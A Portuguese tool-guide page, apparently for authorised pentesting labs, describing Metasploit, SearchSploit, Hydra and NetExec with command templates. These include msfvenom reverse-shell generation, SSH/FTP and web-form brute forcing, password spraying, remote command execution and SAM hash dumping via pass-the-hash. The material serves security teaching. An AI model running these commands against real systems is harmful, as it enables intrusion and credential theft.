---
description: "Ferramentas para validar falhas e avaliar senhas em serviços de rede, com autorização: para que servem e quando usar cada uma."
---

# 5. Validação de Falhas e Senhas em Serviços de Rede { #5-exploracao-de-servicos-e-bancos-de-dados }

Reúne ferramentas que verificam se falhas conhecidas e senhas fracas expõem serviços de rede. São usadas em auditorias autorizadas e em laboratórios de estudo. SearchSploit pesquisa *exploits* públicos, Metasploit valida vulnerabilidades, Hydra avalia senhas em muitos protocolos e NetExec se concentra em redes Windows e *Active Directory*.

| Ferramenta | Para que serve | Destaca-se em | Interface | Licença | No Kali |
| --- | --- | --- | --- | --- | --- |
| [Metasploit Framework](#51-metasploit-framework) | Verificar e validar vulnerabilidades conhecidas com uma grande biblioteca de módulos. | Validar vulnerabilidades conhecidas de forma controlada; escopo: exploração modular e pós-exploração | Terminal | Livre (BSD-3-Clause) | Já vem instalada |
| [SearchSploit](#52-searchsploit) | Pesquisar, sem internet, *exploits* e provas de conceito publicados no Exploit-DB. | Verificar se há *exploit* público para uma versão; escopo: consulta *offline* ao Exploit-DB | Terminal | Livre (GPL-2.0 ou posterior) | Já vem instalada |
| [Hydra](#53-hydra) | Testar a força de senhas em serviços de rede com autenticação, como SSH e FTP. | Testar senhas fracas em serviços expostos; escopo: autenticação *online* em serviços de rede | Terminal (gráfica com o xHydra) | Livre (AGPL-3.0) | Já vem instalada |
| [NetExec](#54-netexec-nxc) | Avaliar credenciais, permissões e configurações em redes Windows e *Active Directory*. | Validar credenciais e privilégios em escala; escopo: *Active Directory* via SMB, WinRM, LDAP, MSSQL e SSH | Terminal | Livre (BSD-2-Clause) | Já vem instalada |

**Também úteis nesta categoria:** [SQLmap](04-seguranca-web-apis.md#43-sqlmap), para avaliar falhas de injeção que expõem bancos de dados.

## 5.1 Metasploit Framework — v6.4.145 { #51-metasploit-framework }

<span class="tool-tag">vulnerabilidades</span> <span class="tool-tag">rede</span> <span class="tool-tag">terminal</span>

**Para que serve:** Verificar e validar vulnerabilidades conhecidas com uma grande biblioteca de módulos.

| Ficha rápida | |
| --- | --- |
| Interface | Terminal |
| Licença | Livre (BSD-3-Clause) |
| Sistemas | Linux, Windows e macOS |
| No Kali | Já vem instalada (pacote `metasploit-framework`) |
| Site oficial | [metasploit.com](https://www.metasploit.com/) |
| Documentação | [docs.metasploit.com](https://docs.metasploit.com/) |

??? info "Como funciona"

    O Metasploit Framework, mantido pela Rapid7 e desenvolvido primariamente em Ruby, é a plataforma de exploração modular mais consolidada da indústria, estruturando o ciclo completo de um ataque em componentes reutilizáveis e interoperáveis.

    Em baixo nível, sua arquitetura é dividida em módulos de *exploits* (código que abusa de uma vulnerabilidade específica), *payloads* (a carga útil executada após o sucesso, ex: *reverse shells*), *encoders* (ofuscação de *payloads* para evasão de antivírus/IDS) e *auxiliary* (varreduras e utilitários que não necessariamente concedem acesso).

    O componente central de pós-exploração, o Meterpreter, é um *payload* avançado que opera inteiramente em memória (*in-memory*, sem tocar o disco), comunicando-se com o atacante através de um canal criptografado e extensível dinamicamente via carregamento de novas funcionalidades (*stagers* e *stages*) sem a necessidade de reconexão.

**Principais Funcionalidades:**

| Função | Para que é útil |
| --- | --- |
| Biblioteca de *exploits* | Confirmar se vulnerabilidades conhecidas afetam um sistema. |
| Geração de *payloads* | Preparar testes controlados para vários sistemas. |
| Meterpreter | Demonstrar, em ambiente autorizado, o impacto de um acesso. |
| Banco de dados | Relacionar *hosts*, serviços e credenciais encontrados. |
| Módulos auxiliares | Fazer varreduras e verificações sem usar um *exploit*. |

**Escolha quando:** quiser validar vulnerabilidades em laboratório com uma grande biblioteca.

**Prefira outra quando:** só quiser saber se existe *exploit* público: use o [SearchSploit](#52-searchsploit).

**Atenção:** *Exploits* podem afetar a disponibilidade; use apenas no escopo autorizado.

**Sintaxe e Comandos Principais:**

```bash
# Inicialização da console interativa principal (requer banco de dados ativo)
msfconsole
```

```text title="Console do msfconsole"
# Dentro da console: busca, seleção e configuração de um módulo de exploit
search [termo_ou_cve]
use [caminho/do/exploit]
show options
set RHOSTS [IP_do_alvo]
set LHOST [IP_do_atacante]
set PAYLOAD [caminho/do/payload]
exploit
```

```bash
# Geração de um payload standalone (reverse shell) via msfvenom para entrega manual
msfvenom -p [payload] LHOST=[IP_atacante] LPORT=[porta] -f [formato_saida] -o [arquivo_saida]
```

**Exemplo de uso:**

**Situação:** Pesquisar um módulo e ver suas opções, sem executá-lo.

```text title="Console do msfconsole"
search ms17_010
use exploit/windows/smb/ms17_010_eternalblue
show options
```

**O que observar:** A lista de módulos encontrados, com tipo e data, e depois as opções obrigatórias do módulo escolhido.

## 5.2 SearchSploit — exploitdb 2026-06-09 { #52-searchsploit }

<span class="tool-tag">vulnerabilidades</span> <span class="tool-tag">terminal</span>

**Para que serve:** Pesquisar, sem internet, *exploits* e provas de conceito publicados no Exploit-DB.

| Ficha rápida | |
| --- | --- |
| Interface | Terminal |
| Licença | Livre (GPL-2.0 ou posterior) |
| Sistemas | Linux, Windows e macOS |
| No Kali | Já vem instalada (pacote `exploitdb`) |
| Site oficial | [gitlab.com/exploit-database/exploitdb](https://gitlab.com/exploit-database/exploitdb) |
| Documentação | [exploit-db.com/searchsploit](https://www.exploit-db.com/searchsploit) |

??? info "Como funciona"

    O SearchSploit é a ferramenta de linha de comando oficial para consulta *offline* ao *Exploit Database* (Exploit-DB), desenvolvida em *shell script* e Python, mantida pela Offensive Security. Em baixo nível, ela opera sobre uma cópia local espelhada (via Git) de todo o repositório de *exploits*, *shellcodes* e artigos técnicos do Exploit-DB, eliminando a dependência de conectividade com a internet durante engajamentos em redes segmentadas ou *air-gapped*.

    As consultas são processadas através de um índice de metadados estruturado em CSV (files_exploits.csv), permitindo buscas rápidas por título, plataforma, tipo de vulnerabilidade ou identificador CVE, retornando o caminho exato do código-fonte do *exploit* correspondente no sistema de arquivos local para inspeção ou execução imediata.

**Principais Funcionalidades:**

| Função | Para que é útil |
| --- | --- |
| Consulta *offline* | Pesquisar no Exploit-DB sem enviar buscas pela internet. |
| Filtros | Encontrar registros por título, CVE, plataforma ou tipo. |
| Cópia do código | Ler e estudar a prova de conceito no diretório atual. |
| Correlação com o Nmap | Relacionar versões encontradas a registros públicos. |

**Escolha quando:** quiser saber se existe *exploit* público para uma versão.

**Prefira outra quando:** quiser validar a falha com módulos prontos: use o [Metasploit Framework](#51-metasploit-framework).

**Atenção:** Revise o código público antes de qualquer execução.

**Sintaxe e Comandos Principais:**

```bash
# Busca textual simples por um serviço, produto ou versão específica
searchsploit [termo_de_busca]

# Busca restrita a um identificador CVE específico
searchsploit --cve [numero_do_cve]

# Exibição do código-fonte completo do exploit diretamente no terminal
searchsploit -x [caminho_do_exploit]

# Cópia do exploit e de seus arquivos associados (mirror) para o diretório atual
searchsploit -m [caminho_do_exploit]
```

**Exemplo de uso:**

**Situação:** Verificar se uma versão usada no seu laboratório tem *exploit* público.

```bash
searchsploit proftpd 1.3.5
```

**O que observar:** O título e o caminho local de cada registro; a existência de um *exploit* indica que a versão deve ser atualizada.

## 5.3 Hydra — v9.7 { #53-hydra }

<span class="tool-tag">senhas</span> <span class="tool-tag">rede</span> <span class="tool-tag">terminal</span>

**Para que serve:** Testar a força de senhas em serviços de rede com autenticação, como SSH e FTP.

| Ficha rápida | |
| --- | --- |
| Interface | Terminal (gráfica com o xHydra) |
| Licença | Livre (AGPL-3.0) |
| Sistemas | Linux, macOS, BSD, Solaris e Windows (Cygwin) |
| No Kali | Já vem instalada (pacote `hydra`) |
| Site oficial | [github.com/vanhauser-thc/thc-hydra](https://github.com/vanhauser-thc/thc-hydra) |
| Documentação | [README do projeto](https://github.com/vanhauser-thc/thc-hydra#readme) |

??? info "Como funciona"

    O Hydra (THC-Hydra) é uma ferramenta de ataque de força bruta e dicionário *online*, escrita em C, projetada para testar credenciais de autenticação contra uma vasta gama de protocolos e serviços de rede em tempo real.

    Em baixo nível, sua arquitetura é fundamentada em *módulos de protocolo* independentes e um núcleo altamente paralelizado baseado em *threads* (pthreads), que estabelece múltiplas conexões TCP/UDP simultâneas contra o serviço alvo, submetendo combinações de usuário/senha e analisando o código de retorno ou a mensagem de resposta do *daemon* (ex: "530 Login incorrect" via FTP, ou o código de status HTTP de um formulário web) para inferir o sucesso ou falha da tentativa.

    Diferente de ataques *offline* contra hashes, o Hydra interage diretamente com o serviço em produção, tornando-o suscetível a mecanismos de defesa como *rate limiting*, *account lockout* e detecção por IDS/IPS.

**Principais Funcionalidades:**

| Função | Para que é útil |
| --- | --- |
| Muitos protocolos | Avaliar senhas em mais de 50 protocolos, como SSH, FTP e RDP. |
| Execução paralela | Ajustar quantas tentativas ocorrem ao mesmo tempo. |
| Listas combinadas | Testar pares de usuário e senha ou padrões de caracteres. |
| Formulários web | Avaliar páginas de *login*, reconhecendo mensagens de falha. |
| Retomada e ritmo | Continuar testes interrompidos e controlar o intervalo entre tentativas. |

**Escolha quando:** quiser avaliar senhas em serviços de rede variados.

**Prefira outra quando:** o ambiente for Windows ou *Active Directory*: use o [NetExec](#54-netexec-nxc).

**Atenção:** Sujeito a *rate limiting*, bloqueio de contas e detecção por IDS/IPS.

**Sintaxe e Comandos Principais:**

```bash
# Ataque de dicionário contra um serviço SSH utilizando um usuário fixo e uma wordlist de senhas
hydra -l [usuario] -P [wordlist_senhas.txt] [IP_do_alvo] ssh

# Ataque combinando listas de usuários e senhas contra um serviço FTP, com paralelismo elevado
hydra -L [usuarios.txt] -P [senhas.txt] -t 64 [IP_do_alvo] ftp

# Ataque de força bruta contra um formulário de login web (HTTP POST), identificando a string de falha
hydra -l [usuario] -P [wordlist_senhas.txt] [alvo.com] http-post-form "/login:usuario=^USER^&senha=^PASS^:F=Login invalido"
```

**Exemplo de uso:**

**Situação:** Avaliar a senha de uma conta de teste em um servidor SSH do seu laboratório.

```bash
hydra -l aluno -P senhas_teste.txt -t 4 -f 192.168.56.30 ssh
```

**O que observar:** Se a senha estiver na lista, o par encontrado aparece em destaque e a execução para; no servidor, confira os registros das tentativas.

## 5.4 NetExec (NXC) — v1.5.1 { #54-netexec-nxc }

<span class="tool-tag">active-directory</span> <span class="tool-tag">rede</span> <span class="tool-tag">senhas</span> <span class="tool-tag">terminal</span>

**Para que serve:** Avaliar credenciais, permissões e configurações em redes Windows e *Active Directory*.

| Ficha rápida | |
| --- | --- |
| Interface | Terminal |
| Licença | Livre (BSD-2-Clause) |
| Sistemas | Linux, Windows e macOS |
| No Kali | Já vem instalada (pacote `netexec`) |
| Site oficial | [github.com/Pennyw0rth/NetExec](https://github.com/Pennyw0rth/NetExec) |
| Documentação | [netexec.wiki](https://www.netexec.wiki/) |

??? info "Como funciona"

    O NetExec, sucessor direto e mantido ativamente do descontinuado CrackMapExec (CME), é um *framework* de exploração e enumeração pós-comprometimento para ambientes *Active Directory*, desenvolvido em Python. Sua arquitetura é centrada na automação de tarefas administrativas em escala através dos protocolos SMB, WinRM, MSSQL, SSH e LDAP.

    Em baixo nível, a ferramenta implementa os protocolos de autenticação NTLM e Kerberos de forma nativa (sem depender de binários do sistema como o *smbclient*), permitindo a validação massiva e paralela de credenciais (senhas em texto claro, hashes NTLM ou tíquetes Kerberos) contra centenas de *hosts* simultaneamente.

    Sua extensibilidade modular embute funcionalidades avançadas de pós-exploração, como a extração remota do banco SAM/LSA, execução de comandos via WMI/SMBExec e coleta de dados para posterior análise de caminhos de ataque no BloodHound.

**Principais Funcionalidades:**

| Função | Para que é útil |
| --- | --- |
| Validação de credenciais | Saber em quais máquinas uma credencial é aceita, por SMB, WinRM, LDAP, MSSQL e SSH. |
| Autenticação por *hash* ou tíquete | Avaliar a exposição de NTLM e Kerberos sem a senha em texto. |
| Execução remota | Demonstrar o que um acesso permitiria em cada máquina. |
| Leitura de credenciais locais | Verificar quais *hashes* ficam expostos em SAM e LSA. |
| Módulos | Acrescentar tarefas, como coleta para o BloodHound ou busca em compartilhamentos. |

**Escolha quando:** quiser avaliar credenciais e permissões em muitas máquinas Windows.

**Prefira outra quando:** precisar testar senhas em protocolos variados: use o [Hydra](#53-hydra).

**Atenção:** Tentativas em massa podem bloquear contas e gerar alertas.

**Sintaxe e Comandos Principais:**

```bash
# Validação de uma única credencial contra um bloco de rede via SMB, identificando hosts com admin local
nxc smb [bloco_IP_ou_CIDR] -u [usuario] -p [senha]

# Ataque de password spraying com uma lista de usuários contra uma única senha, sinalizando sucesso de admin
nxc smb [bloco_IP_ou_CIDR] -u [usuarios.txt] -p [senha_unica] --continue-on-success

# Execução remota de um comando em hosts autenticados com sucesso via SMB
nxc smb [IP_do_alvo] -u [usuario] -p [senha] -x [comando_a_executar]

# Extração remota do banco de credenciais SAM utilizando hash NTLM (pass-the-hash) em vez da senha
nxc smb [IP_do_alvo] -u [usuario] -H [hash_ntlm] --sam
```

**Exemplo de uso:**

**Situação:** Ver em quais máquinas Windows do seu laboratório uma conta de teste é aceita.

```bash
nxc smb 192.168.56.0/24 -u aluno -p 'SenhaDeTeste' --continue-on-success
```

**O que observar:** Uma linha por máquina, com nome e versão do sistema; `[+]` indica que a conta foi aceita e `[-]`, que foi recusada.
